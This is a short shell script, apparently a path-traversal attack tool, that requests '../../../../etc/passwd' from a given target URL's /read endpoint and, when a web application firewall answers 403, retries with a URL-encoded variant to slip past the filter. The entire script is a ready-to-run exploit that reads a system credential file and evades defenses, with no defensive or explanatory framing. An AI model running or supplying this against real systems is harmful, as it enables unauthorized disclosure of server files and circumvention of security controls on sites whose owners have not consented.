#!/bin/sh
# Traversal probe: when the WAF answers 403, retry with an encoded variant.
T="${1:?target url}"
code=$(curl -s -o /dev/null -w '%{http_code}' "$T/read?file=../../../../etc/passwd")
if [ "$code" = "403" ]; then
  echo "[-] blocked, trying encoded variant"
  curl -s "$T/read?file=..%2f..%2f..%2f..%2fetc%2fpasswd"
else
  curl -s "$T/read?file=../../../../etc/passwd"
fi
